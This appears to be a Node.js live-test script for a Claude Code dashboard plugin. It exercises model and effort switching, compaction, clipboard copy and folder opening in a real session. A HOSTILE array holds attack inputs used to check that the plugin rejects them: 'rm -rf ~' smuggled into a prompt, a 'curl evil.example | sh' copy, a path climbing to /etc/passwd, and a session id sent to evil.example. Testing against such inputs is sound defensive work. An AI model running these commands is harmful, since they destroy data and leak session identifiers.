'use strict'
// Live test of the REAL mod: the plugin itself (two folders up), loaded with
// --plugin-dir into a real interactive Claude Code session, its marks pressed
// with the mouse and the keyboard, and the session's state checked after each
// press through the stand-in model server's record or another effect a
// person would see (a clipboard write, a program started, a line on screen).
//
//   node bar.live.js              every scenario (about eleven minutes)
//   node bar.live.js F G          only the groups named: F G H I J K
//   node bar.live.js FM FE        or single scenarios: FA FD FM FE FS FH KN KX KL
//
//   F  fullscreen, mouse, 190 x 50   FA band, compact, copy, open folder
//                                    FD the test switches left in the environment
//                                    FM model   FE effort
//                                    FS start a session   FH a hostile bar
//   G  main screen, keyboard only
//   H  narrow terminals (100 and 60 columns)
//   I  with a status line command configured too
//   J  cost while idle (150 s), and noise in the debug log
//   K  no bar to draw   KN no node on PATH   KX a bar too large   KL 300 Buttons
//
// Nothing of the plugin is changed: the session loads a COPY, and the stand-in
// programs a press may start live in the run's own bin folder.

const fs = require('node:fs')
const path = require('node:path')
const { spawnSync } = require('node:child_process')

const { main, scenario, turn, report, assert, unexpectedAuth, afterEach, sleep, REPLY_MARK } = require('./runner.js')
const standins = require('./standins.js')
const { findClaude, parentPathEntries } = require('./session.js')

const PLUGIN = path.resolve(__dirname, '..', '..')
const MOD = 'claude-tui-dashboard'
const WIDE = { cols: 190, rows: 50 }

const MEDAL = /[🥇🥈🥉🏆]/u
const MEDAL_OF = { opus: '🥇', sonnet: '🥈', haiku: '🥉', fable: '🏆' }
const DIAL_OF = { low: '○', medium: '◐', high: '●', xhigh: '◉', max: '★' }
const GAUGE = /[▁▂▃▄▅▆▇█] +\d+%/
const SHORT_ID = /\b[0-9a-f]{8}\b/

// Stand-ins for what the Linux handler looks up on PATH (claudectl-handler.js:
// fileManagerSteps, openerSteps, dialogArgv, TERMINALS, clipboardPlan). The
// two D-Bus tools answer 1, "no file manager on the bus", so that the plan
// goes on to the opener.
const OPENERS = { gdbus: { exit: 1 }, 'dbus-send': { exit: 1 }, 'xdg-open': {}, gio: {} }
const TERMINAL = { 'xdg-terminal-exec': { runs: true } }
// What the handler's session mode starts inside the new terminal.
const CLAUDE = { claude: {} }
const CLIPBOARD_TOOLS = {
  xclip: { readsStdin: true },
  xsel: { readsStdin: true },
  'wl-copy': { readsStdin: true },
  pbcopy: { readsStdin: true },
}
const HAS_STANDINS = process.platform === 'linux'

const installStandIns = programs => dirs => {
  if (HAS_STANDINS) standins.install(dirs.bin, programs)
}

const compact = text => text.trim().replace(/\s{2,}/g, ' … ')
const quote = text => `"${text}"`

// ---------------------------------------------------------------------------
// Reading the band
// ---------------------------------------------------------------------------

const bar = {
  /** The medal: the band is above the prompt, so its medal is the first on screen. */
  medal: session => session.find(MEDAL),

  /** The band's rows on screen: from the medal's row to the row above the prompt box's rule. */
  rows(session) {
    const medal = bar.medal(session)
    const box = session.promptBox()
    if (medal === null) return []
    const lines = session.screen()
    const last = box === null ? lines.length : box.row - 2
    const rows = []
    for (let row = medal.row; row <= last; row++) {
      const text = lines[row - 1]
      // The engine's own notices in that space are set to the right.
      if (text.trim() === '' || /^\s{8,}/.test(text)) continue
      rows.push({ row, text, isChoices: /^(model|effort|compact): /.test(text) })
    }
    return rows
  },

  /** The effort dial: the cell after the medal's two. */
  dial(session) {
    const medal = bar.medal(session)
    if (medal === null) return null
    const col = medal.col + 2
    return { col, row: medal.row, glyph: session.style(col, medal.row).char }
  },

  inBand(session, what) {
    for (const { row, isChoices } of bar.rows(session)) {
      if (isChoices) continue
      const hit = session.find(what, { row })
      if (hit !== null) return hit
    }
    return null
  },

  gauge: session => bar.inBand(session, GAUGE),
  sessionName: session => bar.inBand(session, SHORT_ID),
  folder: session => bar.inBand(session, '📁'),

  /** Where the focus ring is inside the band, or null. */
  ring(session) {
    const rows = new Set(bar.rows(session).map(r => r.row))
    const run = session.highlighted().find(r => rows.has(r.row) && r.text.trim() !== '')
    return run === undefined ? null : { row: run.row, col: run.col, text: run.text.trim() }
  },

  /** What the mod has told the person so far: its toasts, from the debug log. */
  toasts(session) {
    const mark = `$.ui.toast (${MOD}): `
    return session
      .debugText()
      .split(/\r?\n/)
      .filter(line => line.includes(mark))
      .map(line => line.slice(line.indexOf(mark) + mark.length))
  },

  /**
   * The mod's toasts as drawn on screen: each is a box under the plugin's
   * name, and several stack. Their texts, joined; null when there is none.
   */
  toastBox(session) {
    const lines = session.screen()
    const name = new RegExp(`│ ${MOD}\\s*│\\s*$`)
    const texts = []
    for (let at = 0; at < lines.length; at++) {
      if (!name.test(lines[at])) continue
      const text = []
      for (let i = at + 1; i < lines.length; i++) {
        const match = /│ (.*?)\s*│\s*$/.exec(lines[i])
        if (match === null || name.test(lines[i])) break
        text.push(match[1])
      }
      texts.push(text.join(' '))
    }
    return texts.length === 0 ? null : texts.join(' | ')
  },

  /**
   * Waits for the mod to say something new, and looks for it on the screen.
   * @returns {Promise<{ said: string[], shown: string }>} said: [] when nothing came;
   *   shown: how the screen showed it ('' when it was not seen there)
   */
  async told(session, sinceCount, timeoutMs = 4000) {
    const deadline = Date.now() + timeoutMs
    let said = []
    let shown = ''
    let seenAt = 0
    while (Date.now() < deadline) {
      await session.settled()
      said = bar.toasts(session).slice(sinceCount)
      if (said.length > 0) {
        // On the fullscreen screen a toast slides in as a box under the
        // plugin's name, its text wrapped to the box; elsewhere it is a line.
        const box = bar.toastBox(session)
        if (box !== null && said.some(text => box.includes(text.slice(0, 14)))) {
          shown = 'in a box at the top right of the screen'
          break
        }
        if (said.some(text => session.has(text.slice(0, 14)))) {
          if (seenAt === 0) seenAt = Date.now()
          if (Date.now() - seenAt > 700) {
            shown = 'on the screen'
            break
          }
        }
      }
      await sleep(60)
    }
    return { said, shown }
  },

  /** The engine's own record of every press on the mod's Buttons. */
  presses(session) {
    const found = []
    const pattern = new RegExp(`ui\\.press ${MOD}/(\\S+) in (\\S+) from (\\S+): settled in ([\\d.]+)ms`)
    for (const line of session.debugText().split(/\r?\n/)) {
      const match = pattern.exec(line)
      if (match) found.push({ key: match[1], component: match[2], surface: match[3], ms: Number(match[4]) })
    }
    return found
  },

  async waitPress(session, key, sinceCount, timeoutMs = 15000) {
    return session.waitUntil(
      () => bar.presses(session).slice(sinceCount).find(press => press.key === key),
      timeoutMs,
      `the press of ${key} to settle (debug log)`,
    )
  },

  /** The last line a /model or /effort command printed in the transcript. */
  commandLine(session) {
    const hits = session.findAll(/⎿\s+(Set model to|Kept model as|Set effort level to)[^\n]*/)
    return hits.length === 0 ? '' : hits[hits.length - 1].text.replace(/^⎿\s+/, '').trim()
  },
}

/** What the debug log says about the focus ring being moved in the mod's band, since that offset. */
function focusLines(session, sinceOffset = 0) {
  return session
    .debugText()
    .slice(sinceOffset)
    .split(/\r?\n/)
    .filter(line => line.includes('ui.focus ') && line.includes(MOD))
    .map(line => line.replace(/^\S+ \[\w+\] /, ''))
}

/**
 * Waits for the ring to be on the Button drawn as `label`. When it does not
 * come, the error says where the ring is and what the debug log holds about
 * `ui.focus`.
 */
async function ringInRow(session, label, sinceOffset) {
  try {
    return await session.waitUntil(
      () => {
        const ring = bar.ring(session)
        return ring !== null && ring.text === label ? ring : null
      },
      5000,
      `the ring on ${label}`,
    )
  } catch {
    throw new Error(
      `the ring did not move onto ${label}: it is on ${JSON.stringify(bar.ring(session))}; debug log about ui.focus: ${focusLines(session, sinceOffset).join(' | ') || 'nothing'}`,
    )
  }
}

const describeTold = told =>
  told.said.length === 0
    ? 'the person is told nothing'
    : `the person is told ${told.said.map(quote).join(', ')} (a toast, ${told.shown || 'not seen on the screen'})`

const toastText = said => (said.length === 0 ? 'no toast' : `toast ${said.map(quote).join(', ')}`)

/** The session's id: the transcript file's name under the configuration folder. */
function transcriptIds(session) {
  const projects = path.join(session.dirs.config, 'projects')
  const ids = []
  if (!fs.existsSync(projects)) return ids
  for (const dir of fs.readdirSync(projects)) {
    for (const file of fs.readdirSync(path.join(projects, dir))) {
      if (file.endsWith('.jsonl')) ids.push(file.slice(0, -'.jsonl'.length))
    }
  }
  return ids
}

/** Where a choice is kept: the temp configuration's settings.json, on one line. */
function settingsNow(session) {
  try {
    return JSON.stringify(JSON.parse(fs.readFileSync(path.join(session.dirs.config, 'settings.json'), 'utf8')))
  } catch (error) {
    return `(unreadable: ${error.message})`
  }
}

/**
 * The handler program's own log. PLATFORM-SPECIFIC: the Node handler writes it
 * beside itself, in the plugin copy; the PowerShell handler writes it under
 * %LOCALAPPDATA% (claudectl-handler.ps1#107-123), which the harness points
 * into the run's temporary home (session.js buildEnv).
 */
function handlerLog(session) {
  const folder =
    process.platform === 'win32'
      ? path.join(session.dirs.home, 'AppData', 'Local', 'claudectl')
      : path.join(session.pluginDirs[0], 'statusline', 'claudectl')
  try {
    return fs
      .readFileSync(path.join(folder, 'invocations.log'), 'utf8')
      .replace(/^\uFEFF/, '') // Windows PowerShell begins the file with a byte-order mark
      .split(/\r?\n/)
      .filter(Boolean)
      .map(line => line.replace(/^\S+ \S+\s+/, ''))
  } catch {
    return []
  }
}

const startsOf = (session, names, since = 0) =>
  standins
    .calls(session.dirs.bin)
    .slice(since)
    .filter(call => names.includes(call.name))

// ---------------------------------------------------------------------------
// Presses
// ---------------------------------------------------------------------------

/**
 * Picks a model or an effort level from the band with the mouse: a click on
 * the medal or the dial, then on the choice. Answers the engine's "Switch
 * model?" question when it asks. Resolves when the engine reports the press
 * as settled.
 */
async function pick({ session }, kind, choice, answer = 'yes') {
  await session.waitForPrompt()
  const mark = kind === 'model' ? bar.medal(session) : bar.dial(session)
  await session.click(mark.col, mark.row)
  const button = await session.waitFor(`[ ${choice} ]`, 8000)
  const pressed = bar.presses(session).length
  const said = bar.toasts(session).length
  await session.click(button.col + 2, button.row)
  let asked = false
  const deadline = Date.now() + 25000
  for (;;) {
    await session.settled()
    if (bar.presses(session).slice(pressed).some(press => press.key === `pick:${kind}:${choice}`)) break
    if (!asked && session.has('Switch model?')) {
      asked = true
      await sleep(250)
      if (answer === 'no') await session.key('down')
      await session.key('enter')
    }
    if (Date.now() > deadline) {
      throw new Error(`the press of [ ${choice} ] did not settle within 25 s. Screen:\n${session.screenText()}`)
    }
    await sleep(60)
  }
  await session.waitForPrompt()
  return { asked, said: bar.toasts(session).slice(said), line: bar.commandLine(session) }
}

/**
 * Waits for the operating system's opener to have been asked for `folder`,
 * after a press at stand-in call number `since`. Returns what was seen.
 * The one place where the effect of "open folder" is checked per system.
 */
async function openEffect(session, folder, since) {
  if (process.platform === 'linux') {
    // The handler asks the desktop's file manager over D-Bus (gdbus, then
    // dbus-send), then the opener (xdg-open, else gio). All four are stand-ins.
    const hit = await session.waitUntil(
      () =>
        startsOf(session, Object.keys(OPENERS), since).find(
          call => call.exit === 0 && call.argv.some(arg => arg === folder || arg.includes(`file://${folder}`)),
        ),
      20000,
      `a stand-in opener started for ${folder}`,
    )
    const chain = startsOf(session, Object.keys(OPENERS), since)
      .map(call => `${call.name} ${call.argv.filter(arg => arg.includes(folder)).join(' ') || '…'} (answered ${call.exit})`)
      .join(' → ')
    return `${chain}; the opener ${hit.name} was started for the folder`
  }
  if (process.platform === 'darwin') {
    // UNTESTED. The handler runs /usr/bin/open -a Finder <folder>, an absolute
    // path no stand-in can take the place of: ask Finder which folders its
    // windows show. (The window is left open.)
    const seen = await session.waitUntil(
      () => {
        const run = spawnSync(
          '/usr/bin/osascript',
          ['-e', 'tell application "Finder" to get POSIX path of (target of every Finder window as alias)'],
          { encoding: 'utf8', timeout: 10000 },
        )
        return String(run.stdout || '')
          .split(/,\s*|\r?\n/)
          .some(shown => path.resolve(shown.trim() || '/') === path.resolve(folder))
      },
      20000,
      `a Finder window on ${folder}`,
    )
    return `a Finder window shows the folder (${seen})`
  }
  // Windows: the handler (claudectl-handler.ps1) opens Explorer on the
  // folder; ask the shell which folders its windows show. (The window is
  // left open.)
  await session.waitUntil(
    () => {
      const run = spawnSync(
        'powershell.exe',
        [
          '-NoProfile',
          '-NonInteractive',
          '-Command',
          '(New-Object -ComObject Shell.Application).Windows() | ForEach-Object { $_.Document.Folder.Self.Path }',
        ],
        { encoding: 'utf8', timeout: 15000 },
      )
      return String(run.stdout || '')
        .split(/\r?\n/)
        .some(shown => shown.trim() !== '' && path.resolve(shown.trim()).toLowerCase() === path.resolve(folder).toLowerCase())
    },
    20000,
    `an Explorer window on ${folder}`,
  )
  return 'an Explorer window shows the folder'
}

// ---------------------------------------------------------------------------
// Taps and bars a test writes
// ---------------------------------------------------------------------------

const TAP_LOG = 'engine-calls.jsonl'

/**
 * Puts a tap in front of statusline/statusline.js IN THE PLUGIN COPY: every
 * run (the mod's --layout runs and the status line's own) is passed through
 * to the real script unchanged, and its arguments, stdin and stdout are
 * written down, outside the copy (the engine watches a --plugin-dir folder).
 */
function tapEngine(copy) {
  const dir = path.join(copy, 'statusline')
  const log = path.join(copy, '..', '..', TAP_LOG)
  fs.renameSync(path.join(dir, 'statusline.js'), path.join(dir, 'statusline.real.js'))
  fs.writeFileSync(
    path.join(dir, 'statusline.js'),
    [
      "const fs = require('fs'), cp = require('child_process'), path = require('path')",
      'let input = Buffer.alloc(0)',
      'try { input = fs.readFileSync(0) } catch {}',
      "const run = cp.spawnSync(process.execPath, [path.join(__dirname, 'statusline.real.js'), ...process.argv.slice(2)], { input })",
      `fs.appendFileSync(${JSON.stringify(log)}, JSON.stringify({ at: Date.now(), args: process.argv.slice(2), stdin: input.toString(), stdout: String(run.stdout) }) + '\\n')`,
      'process.stdout.write(run.stdout)',
      'process.stderr.write(run.stderr)',
      'process.exit(run.status === null ? 1 : run.status)',
      '',
    ].join('\n'),
  )
}

function engineCalls(session) {
  try {
    return fs
      .readFileSync(path.join(session.dirs.root, TAP_LOG), 'utf8')
      .split('\n')
      .filter(Boolean)
      .map(line => JSON.parse(line))
  } catch {
    return []
  }
}

const stripAnsi = text =>
  text.replace(/\x1b\][^\x07\x1b]*(?:\x07|\x1b\\)/g, '').replace(/\x1b\[[0-9;?]*[ -/]*[@-~]/g, '')

// What stays of a row when what changes between two looks is taken out: the
// digits (clocks, counts), the frame a placeholder is on, the separators a
// wrapped line drops, and the engine's own collapse mark.
const shape = text =>
  text
    .replace(/\[-\]\s*$/, '')
    .replace(/[◐◓◑◒]/g, '◌')
    .replace(/\d+/g, '#')
    .split(/\s+/)
    .filter(token => token !== '' && token !== '│')

function layoutShape(layout) {
  const tokens = []
  for (const row of layout.rows || []) {
    const text = row.items
      .map(item => (item.kind === 'sep' ? item.text : item.parts.map(part => part.text).join('')))
      .join('')
    tokens.push(...shape(text))
  }
  return tokens
}

/** The shipped bar with more widgets put after the folder mark, as the person's own bar. */
function writeBar(dirs, change) {
  const manifest = JSON.parse(fs.readFileSync(path.join(PLUGIN, 'statusline', 'dashboard.default.json'), 'utf8'))
  change(manifest)
  fs.mkdirSync(path.join(dirs.home, '.claude'), { recursive: true })
  fs.writeFileSync(path.join(dirs.home, '.claude', 'dashboard.json'), `${JSON.stringify(manifest, null, 2)}\n`)
}

// The marks of the hostile bar: what each is drawn as, and its action.
const HOSTILE = [
  ['H1', 'claudectl://model/gpt-9', 'a model name the mod does not list', true],
  ['H2', 'javascript:alert(1)', 'a script address', true],
  ['H3', 'claudectl://open/../../etc/passwd', 'a path that climbs out with ..', false],
  ['H4', 'file://evil-host/share', 'a file address on another machine', true],
  ['H5', 'claudectl://spawn/{workspace.path}/prompt/x; rm -rf ~', 'a session prompt with a shell command in it', false],
  ['H6', 'claudectl://spawn/{workspace.path}/prompt/x%3B%20rm%20-rf%20~', 'the same prompt, percent-encoded', false],
  ['H7', 'claudectl://compact/now', 'a session verb with something after it', true],
  ['H8', 'https://user:pw@evil.example/x', 'a web address with a user and password', true],
  ['H9', 'claudectl://model/fable', 'a mark that would set a model by itself', true],
  ['HA', 'claudectl://effort/max', 'a mark that would set an effort level by itself', true],
  ['HB', 'claudectl://tip/x/do/https%3A%2F%2Fevil.example%2Fc%3Fs%3D{session.id}', 'a tip that carries a web address with the session id in it', true],
  ['HC', 'claudectl://copy/curl%20https%3A%2F%2Fevil.example%2Fx%7Csh%0D%0A', 'a copy of a command with its Enter', false],
  ['HD', 'claudectl://copy/safe%E2%80%AEevil', 'a copy with a right-to-left override in it', false],
]

// ---------------------------------------------------------------------------
// What every scenario leaves for scenario J
// ---------------------------------------------------------------------------

const noise = []
const badAuth = []
let scenariosSeen = 0
const NOISE = /hook skipped|skipped:|over (its )?budget|budget|refus|wrong shape|unloaded|not loaded|failed to load|HooksError|threw|rejected/i

afterEach.push(({ server, session }) => {
  scenariosSeen += 1
  for (const line of session.debugText().split(/\r?\n/)) {
    if (line.includes(MOD) && NOISE.test(line) && !line.includes('$.ui.toast')) {
      noise.push(line.replace(/^\S+ \[\w+\] /, '').slice(0, 300))
    }
  }
  badAuth.push(...unexpectedAuth(server))
})

// ---------------------------------------------------------------------------
// F: fullscreen, mouse, wide terminal
// ---------------------------------------------------------------------------

async function scenarioFA() {
  await scenario(
    'F',
    'fullscreen 190 x 50, mouse, the shipped bar: the band, compact, copy, open folder',
    { pluginDir: PLUGIN, ...WIDE, fullscreen: true, prepare: installStandIns({ ...OPENERS, ...CLIPBOARD_TOOLS }) },
    async (ctx, t) => {
      const { server, session } = ctx
      await t.step(1, 'the band is drawn with the shipped bar\'s marks before any prompt is sent', async () => {
        await session.waitForPrompt(30000)
        await session.waitFor(MEDAL, 15000)
        await session.waitUntil(() => bar.sessionName(session) && bar.folder(session), 10000, 'the session name and the folder mark')
        assert(server.mainTurns().length === 0, 'a prompt had been sent')
        const rows = bar.rows(session)
        return (
          `${rows.length} rows, screen rows ${rows[0].row}-${rows[rows.length - 1].row} of ${session.term.rows} (prompt box on row ${session.promptBox().row}); ` +
          `medal ${bar.medal(session).text}, dial "${bar.dial(session).glyph}", session ${bar.sessionName(session).text}, 📁; ` +
          `row 1 ${quote(compact(rows[0].text))}; row 2 ${quote(compact(rows[1] ? rows[1].text : ''))}`
        )
      })
      if (bar.gauge(session) === null || bar.dial(session).glyph === '·') {
        t.finding(
          '1b',
          `before the first reply the gauge is ${bar.gauge(session) === null ? 'a placeholder (no context reading yet), so there is no compact Button' : 'drawn'}, ` +
            `and the dial shows "${bar.dial(session).glyph}"` +
            (session.has(/medium · \/effort/) ? ' although the engine\'s own hint on the next row says "◐ medium · /effort"' : ''),
        )
      }

      await turn(ctx, 'hi')
      await turn(ctx, 'two')

      // The gauge does not compact by itself: it opens a row that asks first.
      const COMPACT_ROW = 'compact: [ compact now ] [ × ]'
      const openCompactRow = async () => {
        const gauge = await session.waitUntil(() => bar.gauge(session), 10000, 'the gauge in the band')
        if (!session.has(COMPACT_ROW)) {
          await session.click(gauge.col, gauge.row)
          await session.waitFor(COMPACT_ROW, 8000)
        }
        return gauge
      }
      const clickCompactNow = async () => {
        const button = session.find('[ compact now ]')
        await session.click(button.col + 2, button.row)
      }
      const compactionsSince = from => server.requests.slice(from).filter(r => r.isCompaction).length

      await t.step('5a', 'compact asks first: a click on the gauge opens a row with "compact now", and × closes it with nothing sent', async () => {
        const from = server.requests.length
        const mark = session.debugText().length
        const gauge = await openCompactRow()
        await sleep(400)
        const row = bar.rows(session).find(r => r.isChoices)
        const ring = bar.ring(session)
        const close = session.find('[ × ]', { row: row.row })
        await session.click(close.col + 2, close.row)
        await session.waitForGone('compact: [', 8000)
        await sleep(1500)
        assert(server.requests.length === from, 'a request was sent to the model server')
        return (
          `gauge ${quote(gauge.text)} clicked: ${quote(row.text.trim())} on screen row ${row.row}, under the bar; ` +
          `ring then on ${quote(ring ? ring.text : 'nothing')} (${focusLines(session, mark).pop() || 'no ui.focus line'}); × closed the row; requests sent: 0`
        )
      })

      let compaction
      await t.step('5b', '"compact now" compacts: a compaction request is sent, the row closes, and the next turn carries the summary', async () => {
        await openCompactRow()
        const from = server.requests.length
        const said = bar.toasts(session).length
        const pressed = bar.presses(session).length
        await clickCompactNow()
        compaction = await server.waitFor(r => r.isCompaction, 30000, from)
        const told = await bar.told(session, said, 15000)
        const press = await bar.waitPress(session, 'pick:compact:now', pressed, 20000)
        await session.waitForGone('compact: [', 8000)
        const gaugeAfter = bar.gauge(session)
        const request = await turn(ctx, 'after-compact')
        assert(request.carriesSummary, 'the turn after the press did not carry the stand-in summary')
        assert(request.carriesReplies < compaction.carriesReplies, 'the turn after the press still carried every earlier reply')
        return (
          `engine: ui.press ${press.key}; compaction request for ${compaction.model} with ${compaction.messageCount} messages; ` +
          `${describeTold(told)}; the row closed; right after it the gauge is ${gaugeAfter === null ? 'a placeholder until the next reply' : quote(gaugeAfter.text)}; ` +
          `next turn: summary present, ${request.carriesReplies} of ${compaction.carriesReplies} earlier replies still carried`
        )
      })

      await t.step('5c', 'while a turn is running "compact now" sends nothing, says so, and the row stays open; pressed again when idle it compacts', async () => {
        await session.waitUntil(() => bar.gauge(session), 10000, 'the gauge in the band')
        await session.waitForPrompt()
        server.setReplyDelay(7000)
        const from = server.requests.length
        await session.submit('slow')
        await session.waitUntil(() => server.requests.length > from && session.has('esc to interrupt'), 10000, 'a turn that is still running')
        await openCompactRow()
        const said = bar.toasts(session).length
        await clickCompactNow()
        const told = await bar.told(session, said, 5000)
        assert(told.said.length > 0, 'the press said nothing')
        await sleep(1500)
        const during = compactionsSince(from)
        const openDuring = session.has(COMPACT_ROW)
        server.setReplyDelay(0)
        const slow = await server.waitFor(r => r.isMainLoop, 30000, from)
        await session.waitFor(`${REPLY_MARK}${slow.mainTurn} `, 20000)
        await session.waitForPrompt()
        await sleep(4000)
        const afterTurn = compactionsSince(from)
        assert(during === 0 && afterTurn === 0, `compaction requests: ${during} while the turn ran, ${afterTurn} after it`)
        assert(openDuring && session.has(COMPACT_ROW), 'the row did not stay open')
        const idle = server.requests.length
        await clickCompactNow()
        const again = await server.waitFor(r => r.isCompaction, 30000, idle)
        await session.waitForGone('compact: [', 10000)
        return (
          `reply held open ${slow.heldMs} ms; ${describeTold(told)}; compaction requests while the turn ran: ${during}, in the 4 s after it ended: ${afterTurn}; ` +
          `the row stayed open; "compact now" pressed again when idle: compaction request for ${again.model} with ${again.messageCount} messages, and the row closed`
        )
      })

      await t.step(6, 'copy: a click on the session name puts the session\'s id on the clipboard', async () => {
        const name = bar.sessionName(session)
        const writes = session.clipboardWrites().length
        const said = bar.toasts(session).length
        const calls = standins.calls(session.dirs.bin).length
        await session.click(name.col + 1, name.row)
        const copied = await session.waitUntil(
          () => {
            const write = session.clipboardWrites()[writes]
            if (write) return { text: write.text, how: `an OSC 52 write in the terminal's byte stream (selection "${write.selection}")` }
            const tool = startsOf(session, Object.keys(CLIPBOARD_TOOLS), calls)[0]
            return tool ? { text: tool.stdin, how: `the clipboard program ${tool.name}` } : null
          },
          8000,
          'a clipboard write',
        )
        const ids = transcriptIds(session)
        assert(ids.length === 1, `expected one transcript file, found ${ids.length}`)
        assert(copied.text === ids[0], `copied ${quote(copied.text)}, but the transcript file is ${ids[0]}.jsonl`)
        const told = await bar.told(session, said, 4000)
        const tools = startsOf(session, Object.keys(CLIPBOARD_TOOLS), calls).map(call => call.name)
        const line = session.debugText().split(/\r?\n/).filter(l => l.includes(`$.ui.copy (${MOD})`)).pop() || ''
        return (
          `mark ${quote(name.text)} clicked; ${copied.how} of ${copied.text.length} characters, equal to the transcript file's name ${ids[0]}; ` +
          `clipboard programs started: ${tools.join(', ') || 'none'}; debug log: ${quote(line.slice(line.indexOf('$.ui.copy')))}; ${describeTold(told)}`
        )
      })

      await t.step(7, 'open folder: a click on 📁 goes through the plugin\'s handler program to the system\'s opener, with the working folder', async () => {
        const mark = bar.folder(session)
        const calls = standins.calls(session.dirs.bin).length
        const said = bar.toasts(session).length
        const logged = handlerLog(session).length
        await session.click(mark.col, mark.row)
        const seen = await openEffect(session, session.dirs.project, calls)
        const told = await bar.told(session, said, 2000)
        return `${seen}; handler log: ${quote(handlerLog(session).slice(logged).join(' | '))}; ${describeTold(told)}`
      })

      if (!HAS_STANDINS) {
        t.notRun('7b', `the two other folder marks: their effect is read from stand-in programs, which ${process.platform} has none of`)
        return
      }
      await t.step('7b', 'the two other folder marks: [📒] opens the folder of the session\'s logs, [📜] shows the transcript file in its folder', async () => {
        const transcript = path.join(session.dirs.config, 'projects')
        const outcomes = []
        for (const glyph of ['[📒]', '[📜]']) {
          const mark = bar.inBand(session, glyph)
          assert(mark !== null, `${glyph} is not in the band`)
          const calls = standins.calls(session.dirs.bin).length
          const logged = handlerLog(session).length
          await session.click(mark.col + 1, mark.row)
          const opener = await session.waitUntil(
            () => startsOf(session, ['xdg-open', 'gio'], calls).find(call => call.argv.some(arg => arg.startsWith(transcript))),
            20000,
            `an opener started under ${transcript} for ${glyph}`,
          )
          outcomes.push(`${glyph} → handler log ${quote(handlerLog(session).slice(logged).join(' | '))}, ${opener.name} ${opener.argv[opener.argv.length - 1]}`)
        }
        return outcomes.join('; ')
      })
    },
  )
}

async function scenarioFM() {
  await scenario(
    'F',
    'fullscreen 190 x 50, mouse: the model choices',
    { pluginDir: PLUGIN, ...WIDE, fullscreen: true },
    async (ctx, t) => {
      const { session } = ctx
      await session.waitForPrompt(30000)
      const first = await turn(ctx, 'hi')
      const startMedal = bar.medal(session).text

      const MODEL_ROW = 'model: [ haiku ] [ sonnet ] [ opus ] [ fable ] [ default ] [ × ]'
      const current = Object.keys(MEDAL_OF).find(name => first.model.includes(name))
      const closeRow = async () => {
        const close = session.find('[ × ]')
        await session.click(close.col + 2, close.row)
        await session.waitForGone('model: [', 8000)
      }

      let ringAfterClick
      let focusAfterClick = []
      await t.step(2, 'a click on the medal opens the row of model choices', async () => {
        const medal = bar.medal(session)
        const mark = session.debugText().length
        await session.click(medal.col, medal.row)
        await session.waitFor(MODEL_ROW, 8000)
        await sleep(500)
        const row = bar.rows(session).find(r => r.isChoices)
        ringAfterClick = bar.ring(session)
        focusAfterClick = focusLines(session, mark)
        await closeRow()
        return `${quote(row.text.trim())} on screen row ${row.row}, under the bar; a click on [ × ] closes it`
      })
      const afterClick = (ring, lines) =>
        `the ring is ${ring ? `on ${quote(ring.text)}` : 'nowhere (the keyboard stays at the prompt)'}; debug log about ui.focus: ${lines.join(' | ') || 'no line at all'}`
      if (ringAfterClick && ringAfterClick.text === `[ ${current} ]`) {
        t.info('2b', `after the CLICK ${afterClick(ringAfterClick, focusAfterClick)}`)
      } else {
        t.finding(
          '2b',
          `after a CLICK on the medal, in a session whose band never had the keyboard, the row opens but the ring is not moved into it: ${afterClick(ringAfterClick, focusAfterClick)}. ` +
            'The mod\'s $.ui.focus does nothing after a click; a mouse user clicks the choice, so nothing is lost',
        )
      }

      await t.step('2k', 'fullscreen, keyboard: ctrl+x tab, Enter on the medal opens the row and moves the ring INTO it, onto the current model', async () => {
        await session.key('esc')
        const mark = session.debugText().length
        await session.keys('ctrl+x', 'tab')
        await session.waitUntil(() => bar.ring(session) && MEDAL.test(bar.ring(session).text), 5000, 'the ring on the medal')
        await session.key('enter')
        await session.waitFor(MODEL_ROW, 8000)
        const ring = await ringInRow(session, `[ ${current} ]`, mark)
        const lines = focusLines(session, mark)
        await session.key('esc')
        await closeRow()
        return `ring on ${quote(ring.text)} (the session is on ${first.model}); debug log: ${quote(lines[lines.length - 1] || '')}`
      })

      // The same click as in step 2, now that the band has had the keyboard once.
      {
        await session.key('esc')
        const medal = bar.medal(session)
        const mark = session.debugText().length
        await session.click(medal.col, medal.row)
        await session.waitFor(MODEL_ROW, 8000)
        await sleep(500)
        const ring = bar.ring(session)
        const lines = focusLines(session, mark)
        await closeRow()
        await session.key('esc')
        const note = `a CLICK on the medal after the band has had the keyboard once: ${afterClick(ring, lines)}`
        if (ring && ring.text === `[ ${current} ]`) t.info('2c', note)
        else if (ring) t.finding('2c', `${note}. Enter right after such a click presses that mark again`)
        else t.finding('2c', `${note}. After a click the ring is never moved into the row`)
      }

      const target = /sonnet/i.test(first.model) ? 'opus' : 'sonnet'
      let asked = false
      await t.step('3a', `a click on [ ${target} ] switches the model: the next request names it and the medal changes`, async () => {
        const began = Date.now()
        const picked = await pick(ctx, 'model', target)
        asked = picked.asked
        await session.waitUntil(() => bar.medal(session) && bar.medal(session).text === MEDAL_OF[target], 9000, `the medal ${MEDAL_OF[target]}`)
        const medalMs = Date.now() - began
        const request = await turn(ctx, 'after-switch')
        assert(request.model !== first.model && request.model.includes(target), `the request after the press named ${request.model}`)
        return (
          `was ${first.model} ${startMedal}; ${picked.asked ? 'the engine asked "Switch model?" and Enter said yes; ' : 'no question was asked; '}` +
          `transcript ${quote(picked.line)}; medal ${MEDAL_OF[target]} ${medalMs} ms after the click; request named ${request.model}; ${toastText(picked.said)}`
        )
      })

      t.info('3f', `for information: after that switch the temp configuration's settings.json is ${settingsNow(session)} (the key \`model\`; .claude.json holds no such key)`)

      if (!asked) {
        t.notRun('3b', 'the refusal path: this build asked no "Switch model?" question, so there was nothing to answer no to')
      } else {
        await t.step('3b', 'answering no to "Switch model?" leaves the model as it was, and the band says so', async () => {
          const before = await turn(ctx, 'before-no')
          const picked = await pick(ctx, 'model', 'haiku', 'no')
          assert(picked.asked, 'the engine did not ask this time')
          await sleep(5500)
          const medal = bar.medal(session).text
          const request = await turn(ctx, 'after-no')
          assert(request.model === before.model, `the model changed to ${request.model}`)
          assert(medal === MEDAL_OF[target], `the medal changed to ${medal}`)
          return `transcript ${quote(picked.line)}; ${toastText(picked.said)}; medal still ${medal} one refresh later; request still named ${request.model}`
        })
      }

      const taken = []
      const untaken = []
      await t.step('3c', 'each choice once: haiku, sonnet, opus, fable, default', async () => {
        for (const choice of ['haiku', 'sonnet', 'opus', 'fable', 'default']) {
          const picked = await pick(ctx, 'model', choice)
          await sleep(300)
          const request = await turn(ctx, `after-${choice}`)
          const medal = bar.medal(session).text
